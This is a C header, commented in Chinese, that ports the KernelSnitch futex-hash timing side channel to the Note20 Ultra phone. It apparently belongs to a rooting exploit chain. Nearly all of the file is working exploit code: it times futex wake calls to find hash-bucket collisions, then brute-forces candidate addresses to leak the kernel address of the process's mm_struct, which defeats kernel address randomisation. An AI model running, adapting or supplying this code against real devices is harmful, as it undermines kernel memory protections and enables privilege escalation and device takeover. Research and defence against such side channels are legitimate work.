#pragma once
// KernelSnitch (futex-hash 侧信道泄漏 mm_struct) 的 Note20U 移植。
// 合并自 note20u-snapshot-20261031/src/kernelsnitch/{timeutils,utils,futex_hash,kernelsnitch}.h
// 依赖精简为 C 标准库 + Linux syscall，无 Root-My-Galaxy 的 common.h 依赖。
//
// 用法：
//   ks = kernelsnitch_setup(MM_STRUCT_SZ, MM_ORDER, cpu_count, 4, 0, 0);
//   kernelsnitch_find_collisions(ks);
//   if (kernelsnitch_found_collisions(ks)) {
//       kernelsnitch_bruteforce(ks);
//       leaked = ks->mm_struct;   // 或 kernelsnitch_cleanup(ks)
//   }

#define _GNU_SOURCE
#include <stdint.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sched.h>
#include <time.h>
#include <errno.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/resource.h>
#include <pthread.h>
#include <limits.h>

/* ---------------- timeutils.h ---------------- */
static inline size_t ks_rdtsc(void) {
  unsigned long long vct;
  asm volatile("isb" ::: "memory");
  asm volatile("mrs %0, cntvct_el0" : "=r"(vct));
  asm volatile("isb" ::: "memory");
  return (size_t)vct;
}
#define rdtsc_begin() ks_rdtsc()
#define rdtsc_end() ks_rdtsc()

/* ---------------- utils.h（精简） ---------------- */
#ifndef MAX
#define MAX(X, Y) (((X) > (Y)) ? (X) : (Y))
#endif
#ifndef MIN
#define MIN(X, Y) (((X) < (Y)) ? (X) : (Y))
#endif

#define KS_ERR(fmt, ...)                                                     \
  do {                                                                       \
    fprintf(stderr, "[!] " fmt "\n", ##__VA_ARGS__);                         \
    exit(-1);                                                                \
  } while (0)
#define pr_warning(fmt, ...) fprintf(stderr, "[-] " fmt "\n", ##__VA_ARGS__)
#define pr_info(fmt, ...)                                                    \
  do {                                                                       \
    if (ks_verbose) fprintf(stderr, "[*] " fmt "\n", ##__VA_ARGS__);         \
  } while (0)

#define SYSCHK(x)                                                            \
  ({                                                                         \
    __typeof__(x) __res = (x);                                               \
    if (__res == (__typeof__(x))-1)                                          \
      KS_ERR("SYSCHK(" #x ") errno=%d (%s)", errno, strerror(errno));        \
    __res;                                                                   \
  })

#define ASSERT_pr(cond, fmt, ...)                                            \
  do {                                                                       \
    if (!(cond))                                                             \
      KS_ERR("assert(" #cond "): " fmt, ##__VA_ARGS__);                      \
  } while (0)

#ifndef PAGE_SIZE
#define PAGE_SIZE 4096
#endif
#ifndef KS_PAGE_SIZE
#define KS_PAGE_SIZE PAGE_SIZE
#endif

static int ks_verbose = 0;

static inline void pin_to_core(size_t core) {
  cpu_set_t cpuset;
  CPU_ZERO(&cpuset);
  CPU_SET(core, &cpuset);
  SYSCHK(sched_setaffinity(0, sizeof(cpu_set_t), &cpuset));
}

static inline void reset_cpu_pin(void) {
  cpu_set_t cpuset;
  memset(&cpuset, 0xff, sizeof(cpu_set_t));
  SYSCHK(sched_setaffinity(0, sizeof(cpu_set_t), &cpuset));
}

/* ---------------- futex_hash.h ---------------- */
typedef uint32_t u32;
static inline u32 rol32(u32 word, unsigned int shift) {
  return (word << (shift & 31)) | (word >> ((-shift) & 31));
}
#define fallthrough __attribute__((fallthrough));
#define __jhash_mix(a, b, c)                                                 \
  {                                                                          \
    a -= c; a ^= rol32(c, 4);  c += b;                                       \
    b -= a; b ^= rol32(a, 6);  a += c;                                       \
    c -= b; c ^= rol32(b, 8);  b += a;                                       \
    a -= c; a ^= rol32(c, 16); c += b;                                       \
    b -= a; b ^= rol32(a, 19); a += c;                                       \
    c -= b; c ^= rol32(b, 4);  b += a;                                       \
  }
#define __jhash_final(a, b, c)                                               \
  {                                                                          \
    c ^= b; c -= rol32(b, 14);                                               \
    a ^= c; a -= rol32(c, 11);                                               \
    b ^= a; b -= rol32(a, 25);                                               \
    c ^= b; c -= rol32(b, 16);                                               \
    a ^= c; a -= rol32(c, 4);                                                \
    b ^= a; b -= rol32(a, 14);                                               \
    c ^= b; c -= rol32(b, 24);                                               \
  }
#define JHASH_INITVAL 0xdeadbeef
static inline u32 jhash2(const u32 *k, u32 length, u32 initval) {
  u32 a, b, c;
  a = b = c = JHASH_INITVAL + (length << 2) + initval;
  while (length > 3) {
    a += k[0]; b += k[1]; c += k[2];
    __jhash_mix(a, b, c);
    length -= 3; k += 3;
  }
  switch (length) {
  case 3: c += k[2]; fallthrough;
  case 2: b += k[1]; fallthrough;
  case 1: a += k[0]; __jhash_final(a, b, c);
  case 0: break;
  }
  return c;
}

#define OFFSET_OF(TYPE, FIELD) ((size_t)&((TYPE *)0)->FIELD)
#define KS_PAGE_MASK 0xfffULL

typedef union {
  struct {
    uint64_t i_seq;
    unsigned long pgoff;
    unsigned int offset;
  } shared;
  struct {
    void *mm;
    unsigned long address;
    unsigned int offset;
  } priv; /* 原 futex_key_t 里叫 private，C++ 关键字冲突，改名 */
  struct {
    uint64_t ptr;
    unsigned long word;
    unsigned int offset;
  } both;
} ks_futex_key_t;

static uint32_t ks_futex_hash_no_trunc(ks_futex_key_t *key) {
  return jhash2((uint32_t *)key, OFFSET_OF(__typeof__(*key), both.offset) / 4,
                key->both.offset);
}
static uint32_t ks___futex_hash(ks_futex_key_t *key, uint32_t hsz) {
  return ks_futex_hash_no_trunc(key) & (hsz - 1);
}
static unsigned long ks_futex_hashsize = (unsigned long)-1;
static void futex_init(void) {
  unsigned long requested = (unsigned long)sysconf(_SC_NPROCESSORS_ONLN) * 256;
  ks_futex_hashsize = 1;
  while (ks_futex_hashsize < requested)
    ks_futex_hashsize <<= 1;
}
static uint32_t futex_hash(size_t addr, size_t mm) {
  ASSERT_pr(ks_futex_hashsize != (unsigned long)-1,
            "need to call futex_init() first");
  ks_futex_key_t key;
  key.priv.mm = (void *)mm;
  key.priv.address = addr & ~KS_PAGE_MASK;
  key.priv.offset = addr & KS_PAGE_MASK;
  return ks___futex_hash(&key, ks_futex_hashsize);
}

/* ---------------- kernelsnitch.h（核心） ---------------- */
#include <linux/futex.h>

#define FUTEX_SZ (64ULL << 30)
#define FUTEX_MMAP_SZ (1ULL << 30)
#define APPENDED_FUTEXES 1024
#define MULITPLE 4
#define IDENTITY_START KERNELSNITCH_IDENTITY_START
#define IDENTITY_END KERNELSNITCH_IDENTITY_END
#define COARSE_SZ (1ULL << 30)
#define REPEAT_MEASUREMENT 128
#define AVERAGE (1 << 3)
#define KERNELSNITCH_THRESHOLD_MULT 10
#define KERNELSNITCH_COLLISION_CONFIRMATIONS 3

enum ks_state {
  KS_NOT_INIT = 0,
  KS_INIT,
  KS_COLLISIONS_FOUND,
  KS_COLLISIONS_NOT_FOUND,
  KS_MM_FOUND,
  KS_MM_NOT_FOUND,
};

struct kernelsnitch_shared_state {
  volatile size_t mm_struct_sz;
  volatile size_t mm_slab_order;
  volatile size_t verbose;
  size_t collisions;
  size_t thread_cnt;
  size_t cpu_cnt;
  size_t futex_hash_table_size;
  size_t total_futexes;
  size_t appended_futexes;
  size_t repeat_measurement;
  size_t average;
  volatile unsigned char *futexes;
  volatile unsigned char inc_futex[KS_PAGE_SIZE];
  volatile size_t *futex_addrs;
  volatile size_t *times;
  volatile size_t found;
  volatile size_t mm_struct;
  pthread_t *tids;
  pthread_t *increase_tids;
  size_t increase_count;
  size_t increase_id;
  size_t identity_diff;
  enum ks_state state;
  int mte_enabled;
};

#define WAIT()                                                                 \
  do {                                                                         \
    for (size_t _i = 0; _i < 2; ++_i)                                          \
      sched_yield();                                                           \
  } while (0)

static int __futex(unsigned int *uaddr, int op, unsigned int val,
                   const struct timespec *to, unsigned int *uaddr2,
                   unsigned int val3) {
  return syscall(SYS_futex, uaddr, op, val, to, uaddr2, val3);
}

struct ks_inc_arg {
  struct kernelsnitch_shared_state *ks;
  size_t id;
};
static void *__do_increase(void *arg) {
  struct ks_inc_arg *a = (struct ks_inc_arg *)arg;
  struct kernelsnitch_shared_state *ks = a->ks;
  size_t id = a->id;
  SYSCHK(__futex((unsigned int *)&ks->inc_futex[id], FUTEX_WAIT_PRIVATE, 0,
                 NULL, NULL, 0));
  free(a);
  return 0;
}
static void __increase(struct kernelsnitch_shared_state *ks, size_t id,
                       size_t amount) {
  ks->increase_tids = (pthread_t *)calloc(amount, sizeof(*ks->increase_tids));
  ASSERT_pr(ks->increase_tids != NULL, "alloc increase tids");
  ks->increase_count = amount;
  ks->increase_id = id;
  for (size_t i = 0; i < amount; ++i) {
    struct ks_inc_arg *a = (struct ks_inc_arg *)calloc(1, sizeof(*a));
    a->id = id;
    a->ks = ks;
    SYSCHK(pthread_create(&ks->increase_tids[i], 0, __do_increase, (void *)a));
  }
  WAIT();
}
static void __decrease(struct kernelsnitch_shared_state *ks) {
  if (!ks->increase_tids)
    return;
  SYSCHK(__futex((unsigned int *)&ks->inc_futex[ks->increase_id],
                 FUTEX_WAKE_PRIVATE, INT_MAX, NULL, NULL, 0));
  for (size_t i = 0; i < ks->increase_count; ++i)
    SYSCHK(pthread_join(ks->increase_tids[i], NULL));
  free(ks->increase_tids);
  ks->increase_tids = NULL;
  ks->increase_count = 0;
}

static int __compare(const void *a, const void *b) {
  return (*(size_t *)a - *(size_t *)b);
}

static size_t __measure(struct kernelsnitch_shared_state *ks,
                        size_t futex_addr) {
  size_t t0, t1, time = 0;
  size_t __times[REPEAT_MEASUREMENT];
  for (size_t l = 0; l < ks->repeat_measurement; ++l) {
    sched_yield();
    t0 = rdtsc_begin();
    SYSCHK(__futex((unsigned int *)futex_addr, FUTEX_WAKE_PRIVATE, 0, NULL,
                   NULL, 0));
    t1 = rdtsc_end();
    __times[l] = t1 - t0;
  }
  qsort(__times, ks->repeat_measurement, sizeof(size_t), __compare);
  for (size_t l = 0; l < ks->average; ++l)
    time += __times[l];
  time /= ks->average;
  return time;
}

struct ks_range {
  size_t id, start, end;
};
struct ks_mm_leak_arg {
  struct kernelsnitch_shared_state *ks;
  struct ks_range range;
};
static void *__mm_leak(void *arg) {
  struct ks_mm_leak_arg *a = (struct ks_mm_leak_arg *)arg;
  struct kernelsnitch_shared_state *ks = a->ks;
  struct ks_range *r = &a->range;
  size_t mm_slab_sz = KS_PAGE_SIZE << ks->mm_slab_order;
  for (size_t coarse = r->start; coarse < r->end && !ks->found;
       coarse += COARSE_SZ) {
    size_t coarse_end = coarse + COARSE_SZ;
    if (coarse_end > r->end)
      coarse_end = r->end;
    for (size_t slab = coarse; slab < coarse_end && !ks->found;
         slab += mm_slab_sz) {
      for (size_t cand = slab; cand < slab + mm_slab_sz && !ks->found;
           cand += ks->mm_struct_sz) {
        size_t found_hash = 1;
        for (size_t i = 1; i < ks->collisions && found_hash; ++i)
          found_hash = (futex_hash(ks->futex_addrs[0], cand) ==
                        futex_hash(ks->futex_addrs[i], cand));
        if (found_hash) {
          ks->mm_struct = cand;
          ks->found = 1;
          break;
        }
      }
    }
  }
  free(a);
  return 0;
}

struct kernelsnitch_shared_state *kernelsnitch_setup(size_t __mm_struct_sz,
                                                     size_t __mm_slab_order,
                                                     size_t __thread_cnt,
                                                     size_t __collision_cnt,
                                                     size_t __verbose,
                                                     size_t __mte_enabled) {
  struct kernelsnitch_shared_state *ks = (struct kernelsnitch_shared_state *)
      SYSCHK(mmap(0, sizeof(*ks), PROT_READ | PROT_WRITE,
                  MAP_ANON | MAP_SHARED, -1, 0));
  ks->mm_struct = (size_t)-1;
  ks->mm_struct_sz = __mm_struct_sz;
  ks->mm_slab_order = __mm_slab_order;
  ks->cpu_cnt = (size_t)sysconf(_SC_NPROCESSORS_ONLN) * 2;
  ks->thread_cnt = __thread_cnt;
  ks->collisions = __collision_cnt;
  ks->verbose = __verbose;
  ks->mte_enabled = __mte_enabled;
  ks->appended_futexes = APPENDED_FUTEXES;
  ks->repeat_measurement = REPEAT_MEASUREMENT;
  ks->average = AVERAGE;
  ks_verbose = (int)__verbose;

  ks->futex_hash_table_size = 256 * ks->cpu_cnt;
  ks->total_futexes = ks->futex_hash_table_size * ks->collisions * MULITPLE;
  ks->times = (volatile size_t *)SYSCHK(
      mmap(0, sizeof(size_t) * ks->total_futexes, PROT_READ | PROT_WRITE,
           MAP_ANON | MAP_SHARED, -1, 0));
  ks->tids = (pthread_t *)SYSCHK(
      mmap(0, sizeof(pthread_t) * ks->thread_cnt, PROT_READ | PROT_WRITE,
           MAP_ANON | MAP_SHARED, -1, 0));
  ks->futexes = (volatile unsigned char *)SYSCHK(mmap(
      0, FUTEX_SZ, PROT_NONE, MAP_ANON | MAP_PRIVATE | MAP_NORESERVE, -1, 0));
  for (size_t addr = 0; addr < FUTEX_SZ; addr += FUTEX_MMAP_SZ)
    SYSCHK(mmap((void *)((size_t)ks->futexes + addr), FUTEX_MMAP_SZ,
                PROT_READ | PROT_WRITE, MAP_ANON | MAP_SHARED | MAP_FIXED, -1,
                0));

  ks->identity_diff = (IDENTITY_END - IDENTITY_START) / ks->thread_cnt;
  ks->futex_addrs = (volatile size_t *)SYSCHK(mmap(
      0, sizeof(size_t) * (ks->collisions + 1), PROT_READ | PROT_WRITE,
      MAP_ANON | MAP_SHARED, -1, 0));

  pin_to_core(0);
  futex_init();
  ks->state = KS_INIT;
  return ks;
}

void kernelsnitch_find_collisions(struct kernelsnitch_shared_state *ks) {
#define KS_ID 128
  size_t count = 0, wanted = ks->collisions - 1, futex_addr, id;
  ASSERT_pr(ks->state == KS_INIT, "wrong state");
  ASSERT_pr(ks->collisions >= 2, "need at least one collision");

  size_t approx_samples[8];
  fprintf(stderr, "[fc] start\n"); fflush(stderr);
  for (size_t i = 0; i < 8; ++i)
    approx_samples[i] =
        MIN(__measure(ks, (size_t)&ks->futexes[0]),
            __measure(ks, (size_t)&ks->futexes[KS_PAGE_SIZE + 8]));
  qsort(approx_samples, 8, sizeof(approx_samples[0]), __compare);
  size_t approx_time = approx_samples[0];
  fprintf(stderr, "[fc] approx done\n"); fflush(stderr);

  __increase(ks, KS_ID, ks->appended_futexes);
  fprintf(stderr, "[fc] increase done\n"); fflush(stderr);

  ks->futex_addrs[0] = (size_t)&ks->inc_futex[KS_ID];
  for (size_t i = 2; i < ks->total_futexes && count < wanted; ++i) {
    id = (i * KS_PAGE_SIZE) | (i * 8 % KS_PAGE_SIZE);
    if (id >= FUTEX_SZ)
      break;
    futex_addr = (size_t)&ks->futexes[id];
    ks->times[i] = __measure(ks, futex_addr);
    if (ks->times[i] > (approx_time * KERNELSNITCH_THRESHOLD_MULT)) {
      int confirmed = 1;
      for (size_t c = 1; c < KERNELSNITCH_COLLISION_CONFIRMATIONS; ++c) {
        if (__measure(ks, futex_addr) <=
            (approx_time * KERNELSNITCH_THRESHOLD_MULT)) {
          confirmed = 0;
          break;
        }
      }
      if (!confirmed)
        continue;
      count++;
      ks->futex_addrs[count] = futex_addr;
    }
  }
  if (wanted == count)
    ks->state = KS_COLLISIONS_FOUND;
  else
    ks->state = KS_COLLISIONS_NOT_FOUND;
  fprintf(stderr, "[fc] collision loop done\n"); fflush(stderr);
  __decrease(ks);
  fprintf(stderr, "[fc] decrease done\n"); fflush(stderr);
}

size_t kernelsnitch_found_collisions(struct kernelsnitch_shared_state *ks) {
  ASSERT_pr(ks->state == KS_COLLISIONS_FOUND ||
                ks->state == KS_COLLISIONS_NOT_FOUND,
            "wrong state");
  return ks->state == KS_COLLISIONS_FOUND;
}

void kernelsnitch_bruteforce(struct kernelsnitch_shared_state *ks) {
  ASSERT_pr(ks->state == KS_COLLISIONS_FOUND, "wrong state");
  reset_cpu_pin();
  for (size_t i = 0; i < ks->thread_cnt; ++i) {
    struct ks_mm_leak_arg *a =
        (struct ks_mm_leak_arg *)SYSCHK(calloc(1, sizeof(*a)));
    a->ks = ks;
    a->range.id = i;
    a->range.start = IDENTITY_START + ks->identity_diff * i;
    a->range.end = IDENTITY_START + ks->identity_diff * (i + 1);
    if ((a->range.start % COARSE_SZ) != 0)
      a->range.start = (a->range.start & ~(COARSE_SZ - 1));
    if ((a->range.end % COARSE_SZ) != 0)
      a->range.end = ((a->range.end & ~(COARSE_SZ - 1)) + COARSE_SZ);
    if (a->range.end <= a->range.start) {
      free(a);
      ks->tids[i] = 0;
      continue;
    }
    SYSCHK(pthread_create(&ks->tids[i], 0, __mm_leak, a));
  }
  for (size_t i = 0; i < ks->thread_cnt; ++i)
    if (ks->tids[i])
      pthread_join(ks->tids[i], 0);
  ks->state =
      (ks->mm_struct == (size_t)-1) ? KS_MM_NOT_FOUND : KS_MM_FOUND;
}

size_t kernelsnitch_cleanup(struct kernelsnitch_shared_state *ks) {
  size_t ret = ks->mm_struct;
  if (ks->times)
    munmap((void *)ks->times, sizeof(size_t) * ks->total_futexes);
  if (ks->tids)
    munmap((void *)ks->tids, sizeof(pthread_t) * ks->thread_cnt);
  if (ks->futex_addrs)
    munmap((void *)ks->futex_addrs, sizeof(size_t) * (ks->collisions + 1));
  if (ks->futexes)
    munmap((void *)ks->futexes, FUTEX_SZ);
  munmap(ks, sizeof(*ks));
  return ret;
}
